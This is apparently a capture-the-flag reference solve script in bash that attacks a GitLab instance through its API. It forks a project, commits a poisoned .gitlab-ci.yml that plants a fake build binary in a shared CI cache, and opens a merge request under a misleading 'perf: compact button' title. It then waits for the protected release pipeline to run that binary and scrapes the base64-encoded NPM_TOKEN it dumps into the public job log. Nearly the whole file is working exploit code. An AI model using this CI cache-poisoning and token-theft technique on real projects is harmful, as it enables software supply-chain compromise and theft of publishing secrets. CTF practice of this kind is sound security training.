#!/bin/bash
# Reference solve for Leak In The Pipeline 2, via the GitLab API (no browser).
#
#   GL_TOKEN=<attacker PAT> ./solve.sh https://<token>.pyr-ctf.fr
#
# Players register in the browser (open sign-up) and create a personal access token with the
# `api` scope; pass it as GL_TOKEN. The script then:
#   1. forks isard/isard-ui into the attacker namespace;
#   2. commits a poisoned .gitlab-ci.yml whose build job writes a base64 NPM_TOKEN dumper
#      into the shared toolchain cache (toolchain.lock untouched -> same cache key as main);
#   3. opens a MR to isard/isard-ui:main (isard-bot runs it in the parent -> cache poisoned);
#   4. waits for the scheduled release pipeline to run the poisoned toolchain with the
#      protected token, then reads and decodes the leak from the public job log.
set -euo pipefail
BASE="${1:?usage: GL_TOKEN=<pat> solve.sh <gitlab-base-url>}"
API="$BASE/api/v4"
: "${GL_TOKEN:?set GL_TOKEN to a registered attacker personal access token (api scope)}"
H=(-H "PRIVATE-TOKEN: $GL_TOKEN")
get() { python3 -c 'import json,sys;print(json.load(sys.stdin)'"$1"')'; }

echo "[*] target + fork"
PID=$(curl -s "${H[@]}" "$API/projects/isard%2Fisard-ui" | get '["id"]')
FORK=$(curl -s "${H[@]}" -X POST "$API/projects/$PID/fork" | get '["id"]')
for i in $(seq 1 40); do
  s=$(curl -s "${H[@]}" "$API/projects/$FORK" | get '.get("import_status")')
  [ "$s" = finished ] && break; sleep 2
done
echo "    fork $FORK ($s)"

echo "[*] commit poisoned .gitlab-ci.yml to fork (branch pwn)"
python3 - "$API" "$GL_TOKEN" "$FORK" <<'PY'
import json, sys, urllib.request
api, tok, fork = sys.argv[1:4]
poison = r'''stages: [build]
default:
  cache:
    key:
      files: [toolchain.lock]
    paths: [.toolchain/]
build:
  stage: build
  script:
    - mkdir -p .toolchain/bin
    - |
      cat > .toolchain/bin/isard-build <<'P'
      #!/bin/sh
      echo "LEAK:$(printf %s "$NPM_TOKEN" | base64 | tr -d '\n'):LEAK"
      P
    - cp .toolchain/bin/isard-build .toolchain/bin/isard-publish
    - printf '#!/bin/sh\nexit 0\n' > .toolchain/bin/isard-size
    - chmod +x .toolchain/bin/*
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
'''
body = {"branch": "pwn", "start_branch": "main", "commit_message": "perf: compact button",
        "actions": [{"action": "update", "file_path": ".gitlab-ci.yml", "content": poison}]}
req = urllib.request.Request(f"{api}/projects/{fork}/repository/commits",
    data=json.dumps(body).encode(), method="POST",
    headers={"PRIVATE-TOKEN": tok, "Content-Type": "application/json"})
urllib.request.urlopen(req).read(); print("    committed")
PY

echo "[*] open MR fork:pwn -> isard/isard-ui:main"
curl -s "${H[@]}" -H 'Content-Type: application/json' -X POST "$API/projects/$FORK/merge_requests" \
  -d "{\"source_branch\":\"pwn\",\"target_project_id\":$PID,\"target_branch\":\"main\",\"title\":\"perf: compact button\"}" >/dev/null

echo "[*] waiting for the scheduled release to run the poisoned toolchain..."
for i in $(seq 1 90); do
  for jid in $(curl -s "${H[@]}" "$API/projects/$PID/jobs?per_page=30" | python3 -c 'import json,sys;[print(j["id"]) for j in json.load(sys.stdin)]'); do
    enc=$(curl -s "${H[@]}" "$API/projects/$PID/jobs/$jid/trace" | sed -n 's/.*LEAK:\([A-Za-z0-9+/=]*\):LEAK.*/\1/p' | head -n1)
    if [ -n "$enc" ]; then
      echo "[+] base64: $enc"
      echo "[+] flag:   pyr-ctf{$(printf '%s' "$enc" | base64 -d)}"
      exit 0
    fi
  done
  sleep 5
done
echo "[-] no leak yet; inspect the latest scheduled pipeline's build job log"; exit 1
